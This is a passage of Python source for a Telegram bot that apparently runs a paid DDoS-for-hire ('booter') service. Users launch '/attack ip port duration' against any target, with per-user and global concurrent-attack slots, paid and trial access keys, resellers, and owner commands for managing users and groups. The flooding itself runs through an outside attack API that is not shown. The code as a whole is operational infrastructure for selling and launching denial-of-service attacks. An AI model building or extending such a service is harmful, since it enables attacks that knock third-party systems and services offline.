            f"│ ⏱️ DURATION: {duration}s\n"
            f"│ 🔄 CONCURRENT: {concurrent}\n"
            f"│ 🆔 ID: {attack_id[:8] if attack_id else 'N/A'}...\n"
            f"│ ⏰ ENDS AT: {ends_at.strftime('%H:%M:%S UTC')}\n"
            f"└─────────────────────────┘\n\n"
            f"🎮 YOUR SLOTS:\n{slot_display}\n"
            f"📊 GLOBAL STATUS:\n"
            f"├─ YOUR ACTIVE: {new_user_active}/{MAX_CONCURRENT_ATTACKS_PER_USER}\n"
            f"├─ TOTAL ACTIVE: {new_total_active}/{MAX_TOTAL_CONCURRENT_ATTACKS}\n"
            f"└─ REMAINING SLOTS: {MAX_TOTAL_CONCURRENT_ATTACKS - new_total_active}\n\n"
            f"⚠️ You can launch up to {MAX_CONCURRENT_ATTACKS_PER_USER - new_user_active} more attacks!\n\n"
            f"━━━━━━━━━━━━━━━━━━━━━━━\n"
            f"💡 Use /myattacks to check all your attacks!"
        )
        
        await status_msg.edit_text(message)
    else:
        error_msg = response.get("error", "Unknown error")
        
        message = (
            f"❌━━━━━━━━━━━━━━━━━━━━━━━❌\n"
            f"     ❌ ATTACK FAILED ❌\n"
            f"❌━━━━━━━━━━━━━━━━━━━━━━━❌\n\n"
            f"┌─────────────────────────┐\n"
            f"│ 🎯 TARGET: {ip}:{port}\n"
            f"│ ⏱️ DURATION: {duration}s\n"
            f"│ ⚠️ ERROR: {error_msg}\n"
            f"└─────────────────────────┘\n\n"
            f"🔍 POSSIBLE REASONS:\n"
            f"├─• Invalid parameters\n"
            f"├─• Port is blocked\n"
            f"├─• Rate limit exceeded\n"
            f"└─• Service unavailable\n\n"
            f"━━━━━━━━━━━━━━━━━━━━━━━"
        )
        
        db.log_attack(user_id, ip, port, duration, "failed", str(response))
        await status_msg.edit_text(message)

# ============= User Info Commands =============
async def myattacks_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    user_id = update.effective_user.id
    db = context.bot_data.get('db')
    
    if not await is_user_approved(user_id, db):
        await update.message.reply_text("❌ You are not approved to use this bot.")
        return
    
    active_count = get_user_active_attack_count(user_id)
    slot_display = format_attack_slots(active_count, MAX_CONCURRENT_ATTACKS_PER_USER)
    total_active = get_total_active_attacks()
    
    # Show user's active attacks from local tracking
    if user_id in user_active_attacks and len(user_active_attacks[user_id]) > 0:
        message = (
            f"🎯━━━━━━━━━━━━━━━━━━━━━━━🎯\n"
            f"     YOUR ACTIVE ATTACKS\n"
            f"🎯━━━━━━━━━━━━━━━━━━━━━━━🎯\n\n"
            f"📊 YOUR SLOTS:\n{slot_display}\n"
            f"🌍 GLOBAL: {total_active}/{MAX_TOTAL_CONCURRENT_ATTACKS}\n\n"
        )
        
        attack_num = 1
        for attack_id in user_active_attacks[user_id]:
            attack_info = active_attacks.get(attack_id, {})
            if attack_info:
                target = attack_info.get('target', 'Unknown')
                port = attack_info.get('port', 'Unknown')
                duration = attack_info.get('duration', 0)
                concurrent = attack_info.get('concurrent', 1)
                ends_at = attack_info.get('ends_at')
                
                if ends_at:
                    remaining = int((ends_at - get_current_time()).total_seconds())
                    if remaining < 0:
                        remaining = 0
                else:
                    remaining = 0
                
                message += (
                    f"┌─── ATTACK #{attack_num} ───┐\n"
                    f"│ 🔹 TARGET: {target}:{port}\n"
                    f"│ 🔄 CONCURRENT: {concurrent}\n"
                    f"│ ⏱️ TIME LEFT: {remaining}s\n"
                    f"│ ⏱️ DURATION: {duration}s\n"
                    f"└─────────────────────────┘\n\n"
                )
                attack_num += 1
        
        remaining_slots = MAX_CONCURRENT_ATTACKS_PER_USER - active_count
        if remaining_slots > 0:
            message += (
                f"💡 You can launch {remaining_slots} more attack(s)!\n"
                f"   Use /attack to start new attacks!\n"
            )
        
        message += (
            f"━━━━━━━━━━━━━━━━━━━━━━━"
        )
    else:
        message = (
            f"✅━━━━━━━━━━━━━━━━━━━━━━━✅\n"
            f"     NO ACTIVE ATTACKS\n"
            f"✅━━━━━━━━━━━━━━━━━━━━━━━✅\n\n"
            f"🎮 YOUR SLOTS:\n{slot_display}\n"
            f"🌍 GLOBAL: {total_active}/{MAX_TOTAL_CONCURRENT_ATTACKS}\n\n"
            f"💡 Use /attack to start attacks!\n"
            f"   You can run up to {MAX_CONCURRENT_ATTACKS_PER_USER} at once!\n"
            f"━━━━━━━━━━━━━━━━━━━━━━━"
        )
    
    await update.message.reply_text(message)

async def myinfo_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    try:
        user_id = update.effective_user.id
        db = context.bot_data.get('db')
        user = db.get_user(user_id)
        
        if not user:
            await update.message.reply_text("❌ User not found.")
            return
        
        if user.get("approved"):
            expires_at = user.get("expires_at")
            if expires_at:
                expires_at = make_aware(expires_at)
                days_left = (expires_at - get_current_time()).days
                hours_left = int((expires_at - get_current_time()).seconds / 3600)
                expires_str = f"{days_left} days, {hours_left} hours" if days_left >= 0 else "Expired"
            else:
                expires_str = "Never"
            
            active_count = get_user_active_attack_count(user_id)
            max_per_user = MAX_CONCURRENT_ATTACKS_PER_USER
            slot_display = format_attack_slots(active_count, max_per_user)
            can_use_personal = "✅ Yes" if user.get('can_use_personal', 0) else "❌ No"
            is_trial = "🎟️ Yes" if user.get('is_trial', 0) else "💎 No"
            
            message = (
                f"📋━━━━━━━━━━━━━━━━━━━━━━━📋\n"
                f"     ACCOUNT INFORMATION\n"
                f"📋━━━━━━━━━━━━━━━━━━━━━━━📋\n\n"
                f"┌─────────────────────────┐\n"
                f"│ 🆔 USER ID: {user['user_id']}\n"
                f"│ 👤 USERNAME: @{user.get('username', 'N/A')}\n"
                f"│ ✅ STATUS: APPROVED\n"
                f"│ 🎟️ TRIAL: {is_trial}\n"
                f"│ 👑 RESELLER: {'Yes' if user.get('is_reseller', 0) else 'No'}\n"
                f"│ 🔓 PERSONAL USE: {can_use_personal}\n"
                f"│ ⏰ EXPIRES IN: {expires_str}\n"
                f"│ 📊 TOTAL ATTACKS: {user.get('total_attacks', 0)}\n"
                f"│ 🎮 MAX CONCURRENT: {max_per_user}\n"
                f"│ 🔄 CURRENT ACTIVE: {active_count}\n"
                f"└─────────────────────────┘\n\n"
                f"🎮 ATTACK SLOTS:\n{slot_display}\n"
                f"⚠️ You can run {max_per_user} attacks simultaneously!\n"
                f"━━━━━━━━━━━━━━━━━━━━━━━"
            )
        else:
            message = (
                f"❌━━━━━━━━━━━━━━━━━━━━━━━❌\n"
                f"     ACCOUNT NOT APPROVED\n"
                f"❌━━━━━━━━━━━━━━━━━━━━━━━❌\n\n"
                f"┌─────────────────────────┐\n"
                f"│ 🆔 USER ID: {user['user_id']}\n"
                f"│ 👤 USERNAME: @{user.get('username', 'N/A')}\n"
                f"└─────────────────────────┘\n\n"
                f"💡 TO ACTIVATE:\n"
                f"├─• Use /redeem [key] if you have a key\n"
                f"├─• Use /price to view plans\n"
                f"└─• Contact administrator\n"
                f"━━━━━━━━━━━━━━━━━━━━━━━"
            )
        
        await update.message.reply_text(message)
        
    except Exception as e:
        logger.error(f"Myinfo command error: {e}")
        await update.message.reply_text("❌ Error retrieving user information.")

async def mystats_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    user_id = update.effective_user.id
    db = context.bot_data.get('db')
    
    if not await is_user_approved(user_id, db):
        await update.message.reply_text("❌ You are not approved to use this bot.")
        return
    
    stats = db.get_user_attack_stats(user_id)
    success_rate = (stats['successful']/stats['total']*100 if stats['total'] > 0 else 0)
    
    message = (
        f"📊━━━━━━━━━━━━━━━━━━━━━━━📊\n"
        f"     ATTACK STATISTICS\n"
        f"📊━━━━━━━━━━━━━━━━━━━━━━━📊\n\n"
        f"┌─────────────────────────┐\n"
        f"│ 🎯 TOTAL: {stats['total']}\n"
        f"│ ✅ SUCCESSFUL: {stats['successful']}\n"
        f"│ ❌ FAILED: {stats['failed']}\n"
        f"│ 📈 SUCCESS RATE: {success_rate:.1f}%\n"
        f"└─────────────────────────┘\n\n"
        f"━━━━━━━━━━━━━━━━━━━━━━━"
    )
    
    await update.message.reply_text(message)

async def blocked_ports_user_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    blocked_ports_str = get_blocked_ports_list()
    message = (
        f"🚫━━━━━━━━━━━━━━━━━━━━━━━🚫\n"
        f"     BLOCKED PORTS\n"
        f"🚫━━━━━━━━━━━━━━━━━━━━━━━🚫\n\n"
        f"┌─────────────────────────┐\n"
        f"│ 🚫 BLOCKED PORTS:\n"
        f"│   {blocked_ports_str}\n"
        f"│\n"
        f"│ 📊 TOTAL: {len(BLOCKED_PORTS)} PORTS\n"
        f"│ ✅ ALLOWED: {MIN_PORT}-{MAX_PORT}\n"
        f"└─────────────────────────┘\n\n"
        f"💡 TIP: Use common ports like 80, 8080, 25565\n"
        f"━━━━━━━━━━━━━━━━━━━━━━━"
    )
    
    await update.message.reply_text(message)

# ============= Start and Help Commands =============
async def start_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    try:
        user_id = update.effective_user.id
        username = update.effective_user.username or str(user_id)
        db = context.bot_data.get('db')
        
        user = db.get_user(user_id)
        if not user:
            db.create_user(user_id, username)
        
        if await is_user_approved(user_id, db):
            user_data = db.get_user(user_id)
            expires_at = user_data.get("expires_at")
            days_left = 0
            if expires_at:
                expires_at = make_aware(expires_at)
                days_left = (expires_at - get_current_time()).days
                if days_left < 0:
                    days_left = 0
            
            is_trial = user_data.get('is_trial', 0)
            trial_text = "🎟️ TRIAL" if is_trial else "💎 PREMIUM"
            
            message = (
                f"✅━━━━━━━━━━━━━━━━━━━━━━━✅\n"
                f"     WELCOME BACK!\n"
                f"✅━━━━━━━━━━━━━━━━━━━━━━━✅\n\n"
                f"┌─────────────────────────┐\n"
                f"│ 👤 USER: @{username}\n"
                f"│ ✅ STATUS: ACTIVE\n"
                f"│ 🎟️ TYPE: {trial_text}\n"
                f"│ 📅 EXPIRES IN: {days_left} DAYS\n"
                f"│ 🎮 MAX CONCURRENT: {MAX_CONCURRENT_ATTACKS_PER_USER}\n"
                f"└─────────────────────────┘\n\n"
                f"📱 AVAILABLE COMMANDS:\n"
                f"├─🔹 /attack ip port duration - Launch attack (max {MAX_ATTACK_DURATION}s)\n"
                f"├─🔹 /myattacks - Check active attacks\n"
                f"├─🔹 /myinfo - View account info\n"
                f"├─🔹 /mystats - Attack statistics\n"
                f"├─🔹 /blockedports - Blocked ports\n"
                f"├─🔹 /price - View pricing plans\n"
                f"└─🔹 /help - All commands\n\n"
                f"⚠️ RULES:\n"
                f"├─• {MAX_CONCURRENT_ATTACKS_PER_USER} attacks at a time\n"
                f"├─• NO personal use (unless allowed)\n"
                f"└─• Use ONLY in authorized groups\n\n"
                f"━━━━━━━━━━━━━━━━━━━━━━━"
            )
        else:
            message = (
                f"❌━━━━━━━━━━━━━━━━━━━━━━━❌\n"
                f"     ACCESS DENIED\n"
                f"❌━━━━━━━━━━━━━━━━━━━━━━━❌\n\n"
                f"┌─────────────────────────┐\n"
                f"│ 👤 USER: @{username}\n"
                f"│ ❌ STATUS: NOT APPROVED\n"
                f"└─────────────────────────┘\n\n"
                f"💡 OPTIONS:\n"
                f"├─• /redeem [key] - if you have a key\n"
                f"├─• /price - View pricing plans\n"
                f"└─• Contact administrator for access\n\n"
                f"🎟️ TRIAL KEYS AVAILABLE:\n"
                f"└─ Contact reseller for {TRIAL_DURATION_HOURS} hour trial\n\n"
                f"━━━━━━━━━━━━━━━━━━━━━━━"
            )
        
        await update.message.reply_text(message)
        
    except Exception as e:
        logger.error(f"Start command error: {e}")
        try:
            user_id = update.effective_user.id
            username = update.effective_user.username or str(user_id)
            db = context.bot_data.get('db')
            
            if await is_user_approved(user_id, db):
                await update.message.reply_text(
                    f"✅ Welcome back @{username}!\nUse /help to see commands.\n\n⚠️ {MAX_CONCURRENT_ATTACKS_PER_USER} attacks at a time!"
                )
            else:
                await update.message.reply_text(
                    f"❌ Access denied @{username}!\nUse /redeem or /price for plans."
                )
        except:
            await update.message.reply_text("❌ An error occurred. Please try again later.")

async def help_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    user_id = update.effective_user.id
    db = context.bot_data.get('db')
    is_owner = user_id == OWNER_ID
    is_reseller = db.is_reseller(user_id) if db else False
    is_approved = await is_user_approved(user_id, db) if db else False
    
    message = "🤖━━━━━━━━━━━━━━━━━━━━━━━🤖\n"
    message += "     BOT COMMANDS\n"
    message += "🤖━━━━━━━━━━━━━━━━━━━━━━━🤖\n\n"
    
    message += "📱 USER COMMANDS:\n"
    message += "├─🔹 /start - Start the bot\n"
    message += "├─🔹 /help - Show this menu\n"
    message += "├─🔹 /price - View pricing plans\n"
    message += "├─🔹 /redeem [key] - Redeem key (paid or trial)\n"
    
    if is_approved:
        message += f"├─🔹 /attack ip port duration - Launch attack (max {MAX_ATTACK_DURATION}s)\n"
        message += "├─🔹 /myattacks - Check active attacks\n"
        message += "├─🔹 /myinfo - View account info\n"
        message += "├─🔹 /mystats - Attack statistics\n"
        message += f"├─🔹 /blockedports - Blocked ports\n"
        message += f"└─🔹 ⚠️ MAX CONCURRENT ATTACKS: {MAX_CONCURRENT_ATTACKS_PER_USER}\n"
    else:
        message += "└─🔹 /blockedports - Blocked ports\n"
    
    if is_reseller or is_owner:
        message += "\n💼 RESELLER COMMANDS:\n"
        message += "├─🔹 /genkey [days] - Generate paid key (1-365 days)\n"
        message += f"├─🔹 /trial [count] - Generate {TRIAL_DURATION_HOURS}h trial keys\n"
        message += "├─🔹 /trialstats - View trial key statistics\n"
        message += "├─🔹 /keys - View your keys\n"
        message += "└─🔹 /approveuser [id] [days] - Approve user\n"
    
    if is_owner:
        message += "\n👑 OWNER COMMANDS:\n"
        message += "├─🔹 /disapprove [id] - Disapprove user\n"
        message += "├─🔹 /delkey [key] - Delete key\n"
        message += "├─🔹 /keys all - View all keys\n"
        message += "├─🔹 /addreseller [id] - Add reseller\n"
        message += "├─🔹 /removereseller [id] - Remove reseller\n"
        message += "├─🔹 /resellers - List resellers\n"
        message += "├─🔹 /addpersonal [id] - Allow personal use\n"
        message += "├─🔹 /removepersonal [id] - Revoke personal use\n"
        message += "├─🔹 /personalusers - List personal users\n"
        message += "├─🔹 /addgroup [id] [name] - Add allowed group\n"
        message += "├─🔹 /removegroup [id] - Remove group\n"
        message += "├─🔹 /groups - List groups\n"
        message += "├─🔹 /users - List users\n"
        message += "├─🔹 /status - API health\n"
        message += "├─🔹 /running - Running attacks\n"
        message += "├─🔹 /stats - Bot statistics\n"
        message += "├─🔹 /broadcast [msg] - Send message to all users\n"
        message += "├─🔹 /broadcast_test [msg] - Test broadcast\n"
        message += "├─🔹 /broadcast_status - View broadcast history\n"
        message += "├─🔹 /confirm_broadcast - Confirm broadcast\n"
        message += "├─🔹 /cancel_broadcast - Cancel broadcast\n"
        message += "└─🔹 /blockedports - Blocked ports\n"
    
    message += f"\n⚠️ IMPORTANT RULES:\n"
    message += f"├─• {MAX_CONCURRENT_ATTACKS_PER_USER} attacks per user at a time!\n"
    message += f"├─• Global limit: {MAX_TOTAL_CONCURRENT_ATTACKS} attacks\n"
    message += "├─• NO personal/private use (unless allowed)\n"
    message += "├─• Use ONLY in authorized groups\n"
    message += f"├─• Trial keys valid for {TRIAL_DURATION_HOURS} hours\n"
    message += "└─• Violation = Permanent ban\n"
    
    message += "\n━━━━━━━━━━━━━━━━━━━━━━━"
    
    await update.message.reply_text(message)

# ============= Owner Admin Commands =============
@owner_required
async def disapprove_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    try:
        if len(context.args) < 1:
            await update.message.reply_text("❌ Usage: /disapprove <user_id>")
            return
        
        user_id = int(context.args[0])
        db = context.bot_data.get('db')
        
        if db.disapprove_user(user_id):
            await update.message.reply_text(f"✅ User {user_id} has been disapproved.")
            
            try:
                await context.bot.send_message(
                    user_id,
                    "❌ Your access has been revoked. Please contact admin for more information."
                )
            except Exception as e:
                logger.error(f"Failed to notify user: {e}")
        else:
            await update.message.reply_text("❌ Failed to disapprove user.")
            
    except ValueError:
        await update.message.reply_text("❌ Invalid user ID.")
    except Exception as e:
        logger.error(f"Disapprove error: {e}")
        await update.message.reply_text(f"❌ Error: {str(e)}")

@owner_required
async def status_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    status_msg = await update.message.reply_text("🔄 Checking API health status...")
    
    health = check_api_health()
    
    if health.get("status") == "ok":
        message = f"✅ API Status: Healthy\n\n🌐 API URL: {API_URL}"
    else:
        message = f"❌ API Status: Unhealthy\n\nError: {health.get('error', 'Unknown error')}"
    
    await status_msg.edit_text(message)

@owner_required
async def running_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    status_msg = await update.message.reply_text("🔄 Fetching active attacks...")
    
    attacks = check_running_attacks()
    
    if attacks.get("success"):
        active_attacks_list = attacks.get("activeAttacks", [])
        if active_attacks_list:
            message = f"🎯 Active Attacks ({len(active_attacks_list)})\n\n"
            for attack in active_attacks_list[:10]:
                message += f"🔹 Target: {attack['target']}:{attack['port']}\n   ⏱️ Expires in: {attack['expiresIn']}s\n\n"
        else:
            message = "✅ No active attacks running."
    else:
        message = f"❌ Failed to fetch active attacks\n\nError: {attacks.get('error', 'Unknown error')}"
    
    await status_msg.edit_text(message)

@owner_required
async def users_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    try:
        db = context.bot_data.get('db')
        users = db.get_all_users()
        
        if not users:
            await update.message.reply_text("📭 No users found.")
            return
        
        approved_count = sum(1 for u in users if u.get("approved", 0))
        total_attacks = sum(u.get("total_attacks", 0) for u in users)
        
        message = f"👥 User Statistics\n\n📊 Total Users: {len(users)}\n✅ Approved Users: {approved_count}\n🎯 Total Attacks: {total_attacks}\n🎮 Max Concurrent: {MAX_CONCURRENT_ATTACKS_PER_USER}\n\n📋 User List:\n"
        
        for idx, user in enumerate(users[:10], 1):
            user_id = user.get('user_id', 'Unknown')
            status = "✅" if user.get("approved", 0) else "❌"
            attacks_count = user.get("total_attacks", 0)
            personal = "🔓" if user.get("can_use_personal", 0) else "🔒"
            trial = "🎟️" if user.get("is_trial", 0) else "💎"
            message += f"{idx}. {user_id} {status} {personal} {trial} - {attacks_count} attacks\n"
        
        if len(users) > 10:
            message += f"\n*And {len(users) - 10} more users...*"
        
        await update.message.reply_text(message)
        
    except Exception as e:
        logger.error(f"Users command error: {e}")
        await update.message.reply_text(f"❌ Error: {str(e)}")

@owner_required
async def stats_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    try:
        db = context.bot_data.get('db')
        users = db.get_all_users()
        approved_users = [u for u in users if u.get("approved", 0)]
        total_attacks = sum(u.get("total_attacks", 0) for u in users)
        
        resellers = db.get_resellers()
        allowed_groups = db.get_allowed_groups()
        key_stats = db.get_key_stats()
        personal_users = db.get_personal_users()
        
        total_active = get_total_active_attacks()
        
        active_users = set()
        for attack_id, attack_info in active_attacks.items():
            active_users.add(attack_info.get('user_id'))
        
        message = (
            f"📊━━━━━━━━━━━━━━━━━━━━━━━📊\n"
            f"     BOT STATISTICS\n"
            f"📊━━━━━━━━━━━━━━━━━━━━━━━📊\n\n"
            f"┌─────────────────────────┐\n"
            f"│ 👥 USERS:\n"
            f"│   ├─ TOTAL: {len(users)}\n"
            f"│   ├─ APPROVED: {len(approved_users)}\n"
            f"│   └─ PERSONAL: {len(personal_users)}\n"
            f"│\n"
            f"│ 🎯 ATTACKS:\n"
            f"│   ├─ TOTAL: {total_attacks}\n"
            f"│   ├─ CURRENTLY ACTIVE: {total_active}\n"
            f"│   └─ ACTIVE USERS: {len(active_users)}\n"
            f"│\n"
            f"│ 🔑 KEYS:\n"
            f"│   ├─ TOTAL: {key_stats['total']}\n"
            f"│   ├─ REDEEMED: {key_stats['redeemed']}\n"
            f"│   ├─ UNUSED: {key_stats['unused']}\n"
            f"│   ├─ EXPIRED: {key_stats['expired']}\n"
            f"│   └─ TRIAL: {key_stats['trial']}\n"
            f"│\n"
            f"│ 👑 RESELLERS: {len(resellers)}\n"
            f"│ 📢 ALLOWED GROUPS: {len(allowed_groups)}\n"
            f"│ 🎮 MAX PER USER: {MAX_CONCURRENT_ATTACKS_PER_USER}\n"
            f"│ 🌍 MAX GLOBAL: {MAX_TOTAL_CONCURRENT_ATTACKS}\n"
            f"│ ⏱️ MAX DURATION: {MAX_ATTACK_DURATION}s\n"
            f"│ ⏱️ MIN DURATION: {MIN_ATTACK_DURATION}s\n"
            f"│ 🎟️ TRIAL HOURS: {TRIAL_DURATION_HOURS}\n"
            f"└─────────────────────────┘\n"
            f"━━━━━━━━━━━━━━━━━━━━━━━"
        )
        
        await update.message.reply_text(message)
        
    except Exception as e:
        logger.error(f"Stats command error: {e}")
        await update.message.reply_text(f"❌ Error: {str(e)}")

@owner_required
async def add_reseller_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    try:
        if len(context.args) < 1:
            await update.message.reply_text("❌ Usage: /addreseller <user_id>")
            return
        
        user_id = int(context.args[0])
        username = context.args[1] if len(context.args) > 1 else None
        db = context.bot_data.get('db')
        
        if db.add_reseller(user_id, username, update.effective_user.id):
            await update.message.reply_text(f"✅ User {user_id} has been added as a reseller!")
            
            try:
                await context.bot.send_message(
                    user_id,
                    f"🎉 Congratulations! You have been promoted to Reseller!\n\n"
                    f"Your permissions:\n"
                    f"🔹 /genkey <days> - Generate activation keys\n"
                    f"🔹 /trial <count> - Generate trial keys\n"
                    f"🔹 /approveuser <user_id> <days> - Approve users\n"
                    f"🔹 /keys - View your generated keys\n\n"
                    f"⚠️ Note: Users you approve can run {MAX_CONCURRENT_ATTACKS_PER_USER} attacks at once!"
                )
            except Exception as e:
                logger.error(f"Failed to notify reseller: {e}")
        else:
            await update.message.reply_text("❌ Failed to add reseller.")
            
    except ValueError:
        await update.message.reply_text("❌ Invalid user ID.")
    except Exception as e:
        logger.error(f"Add reseller error: {e}")
        await update.message.reply_text(f"❌ Error: {str(e)}")

@owner_required
async def remove_reseller_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    try:
        if len(context.args) < 1:
            await update.message.reply_text("❌ Usage: /removereseller <user_id>")
            return
        
        user_id = int(context.args[0])
        db = context.bot_data.get('db')
        
        if db.remove_reseller(user_id):
            await update.message.reply_text(f"✅ User {user_id} has been removed as a reseller.")
            
            try:
                await context.bot.send_message(
                    user_id,
                    "❌ Your reseller status has been revoked. Please contact admin."
                )
            except Exception as e:
                logger.error(f"Failed to notify user: {e}")
        else:
            await update.message.reply_text("❌ Failed to remove reseller.")
            
    except ValueError:
        await update.message.reply_text("❌ Invalid user ID.")
    except Exception as e:
        logger.error(f"Remove reseller error: {e}")
        await update.message.reply_text(f"❌ Error: {str(e)}")

@owner_required
async def resellers_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    try:
        db = context.bot_data.get('db')
        resellers = db.get_resellers()
        
        if not resellers:
            await update.message.reply_text("📭 No resellers found.")
            return
        
        message = f"👑 Resellers List\n\n"
        for idx, reseller in enumerate(resellers, 1):
            message += (
                f"{idx}. User ID: {reseller['user_id']}\n"
                f"   Username: @{reseller.get('username', 'N/A')}\n"
                f"   Total Approved: {reseller.get('total_approved', 0)}\n"
                f"   Keys Generated: {reseller.get('total_keys_generated', 0)}\n\n"
            )
        
        await update.message.reply_text(message)
        
    except Exception as e:
        logger.error(f"Resellers command error: {e}")
        await update.message.reply_text(f"❌ Error: {str(e)}")

@owner_required
async def add_personal_user_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    try:
        if len(context.args) < 1:
            await update.message.reply_text(
                "👤━━━━━━━━━━━━━━━━━━━━━━━👤\n"
                "     ADD PERSONAL USER\n"
                "👤━━━━━━━━━━━━━━━━━━━━━━━👤\n\n"
                "❌ Usage: /addpersonal <user_id>\n\n"
                "Example: /addpersonal 123456789\n\n"
                "📝 This allows user to use bot in:\n"
                "├─• Private chats\n"
                "├─• Personal messages\n"
                "└─• Anywhere they want\n\n"
                "⚠️ Use carefully!"
            )
            return
        
        user_id = int(context.args[0])
        db = context.bot_data.get('db')
        
        if db.add_personal_user(user_id):
            await update.message.reply_text(
                f"✅━━━━━━━━━━━━━━━━━━━━━━━✅\n"
                f"     PERSONAL USER ADDED\n"
                f"✅━━━━━━━━━━━━━━━━━━━━━━━✅\n\n"
                f"┌─────────────────────────┐\n"
                f"│ 👤 USER ID: {user_id}\n"
                f"│ ✅ STATUS: PERSONAL USE ALLOWED\n"
                f"└─────────────────────────┘\n\n"
                f"📝 This user can now use the bot\n"
                f"   in private chats!\n"
                f"━━━━━━━━━━━━━━━━━━━━━━━"
            )
            
            try:
                await context.bot.send_message(
                    user_id,
                    f"✅━━━━━━━━━━━━━━━━━━━━━━━✅\n"
                    f"     PERSONAL ACCESS GRANTED\n"
                    f"✅━━━━━━━━━━━━━━━━━━━━━━━✅\n\n"
                    f"┌─────────────────────────┐\n"
                    f"│ 🎉 Congratulations!\n"
                    f"│ You can now use this bot\n"
                    f"│ in private chats!\n"
                    f"└─────────────────────────┘\n\n"
                    f"⚠️ Remember: You can run\n"
                    f"   {MAX_CONCURRENT_ATTACKS_PER_USER} attacks at once!\n"
                    f"━━━━━━━━━━━━━━━━━━━━━━━"
                )
            except Exception as e:
                logger.error(f"Failed to notify user: {e}")
        else:
            await update.message.reply_text("❌ Failed to add personal user. User might not exist.")
            
    except ValueError:
        await update.message.reply_text("❌ Invalid user ID.")
    except Exception as e:
        logger.error(f"Add personal user error: {e}")
        await update.message.reply_text(f"❌ Error: {str(e)}")

@owner_required
async def remove_personal_user_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    try:
        if len(context.args) < 1:
            await update.message.reply_text("❌ Usage: /removepersonal <user_id>")
            return
        
        user_id = int(context.args[0])
        db = context.bot_data.get('db')
        
        if db.remove_personal_user(user_id):
            await update.message.reply_text(
                f"✅━━━━━━━━━━━━━━━━━━━━━━━✅\n"
                f"     PERSONAL USER REMOVED\n"
                f"✅━━━━━━━━━━━━━━━━━━━━━━━✅\n\n"
                f"┌─────────────────────────┐\n"
                f"│ 👤 USER ID: {user_id}\n"
                f"│ ❌ STATUS: PERSONAL USE REVOKED\n"
                f"└─────────────────────────┘\n\n"
                f"📝 This user can now ONLY use\n"
                f"   the bot in authorized groups.\n"
                f"━━━━━━━━━━━━━━━━━━━━━━━"
            )
            
            try:
                await context.bot.send_message(
                    user_id,
                    f"❌━━━━━━━━━━━━━━━━━━━━━━━❌\n"
                    f"     PERSONAL ACCESS REVOKED\n"
                    f"❌━━━━━━━━━━━━━━━━━━━━━━━❌\n\n"
                    f"┌─────────────────────────┐\n"
                    f"│ ⚠️ Your personal use\n"
                    f"│    permission has been\n"
                    f"│    revoked!\n"
                    f"└─────────────────────────┘\n\n"
                    f"📝 You can now ONLY use\n"
                    f"   the bot in authorized\n"
                    f"   groups.\n"
                    f"━━━━━━━━━━━━━━━━━━━━━━━"
                )
            except Exception as e:
                logger.error(f"Failed to notify user: {e}")
        else:
            await update.message.reply_text("❌ Failed to remove personal user.")
            
    except ValueError:
        await update.message.reply_text("❌ Invalid user ID.")
    except Exception as e:
        logger.error(f"Remove personal user error: {e}")
        await update.message.reply_text(f"❌ Error: {str(e)}")

@owner_required
async def personal_users_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    try:
        db = context.bot_data.get('db')
        personal_users = db.get_personal_users()
        
        if not personal_users:
            await update.message.reply_text(
                "👤━━━━━━━━━━━━━━━━━━━━━━━👤\n"
                "     PERSONAL USERS LIST\n"
                "👤━━━━━━━━━━━━━━━━━━━━━━━👤\n\n"
                "❌ No personal users found.\n\n"
                "💡 Use /addpersonal to add users.\n"
                f"━━━━━━━━━━━━━━━━━━━━━━━"
            )
            return
        
        message = (
            f"👤━━━━━━━━━━━━━━━━━━━━━━━👤\n"
            f"     PERSONAL USERS LIST\n"
            f"👤━━━━━━━━━━━━━━━━━━━━━━━👤\n\n"
            f"📊 Total: {len(personal_users)}\n\n"
        )
        
        for idx, user in enumerate(personal_users, 1):
            user_id = user.get('user_id', 'Unknown')
            username = user.get('username', 'N/A')
            approved = "✅" if user.get('approved', 0) else "❌"
            
            message += (
                f"{idx}. 🆔 {user_id}\n"
                f"   ├─👤 @{username}\n"
                f"   ├─📊 Status: {approved}\n"
                f"   └─🎯 Attacks: {user.get('total_attacks', 0)}\n\n"
            )
        
        message += (
            f"━━━━━━━━━━━━━━━━━━━━━━━"
        )
        
        await update.message.reply_text(message)
        
    except Exception as e:
        logger.error(f"Personal users command error: {e}")
        await update.message.reply_text(f"❌ Error: {str(e)}")

@owner_required
async def add_group_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    try:
        if len(context.args) < 1:
            await update.message.reply_text("❌ Usage: /addgroup <group_id> [group_name]")
            return
        
        group_id = int(context.args[0])
        group_name = ' '.join(context.args[1:]) if len(context.args) > 1 else None
        db = context.bot_data.get('db')
        
        if db.add_allowed_group(group_id, group_name, update.effective_user.id):
            await update.message.reply_text(f"✅ Group {group_id} has been added to allowed groups!")
        else:
            await update.message.reply_text("❌ Failed to add group.")
            
    except ValueError:
        await update.message.reply_text("❌ Invalid group ID.")
    except Exception as e:
        logger.error(f"Add group error: {e}")
        await update.message.reply_text(f"❌ Error: {str(e)}")

@owner_required
async def remove_group_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    try:
        if len(context.args) < 1:
            await update.message.reply_text("❌ Usage: /removegroup <group_id>")
            return
        
        group_id = int(context.args[0])
        db = context.bot_data.get('db')
        
        if db.remove_allowed_group(group_id):
            await update.message.reply_text(f"✅ Group {group_id} has been removed from allowed groups.")
        else:
            await update.message.reply_text("❌ Failed to remove group.")
            
    except ValueError:
        await update.message.reply_text("❌ Invalid group ID.")
    except Exception as e:
        logger.error(f"Remove group error: {e}")
        await update.message.reply_text(f"❌ Error: {str(e)}")

@owner_required
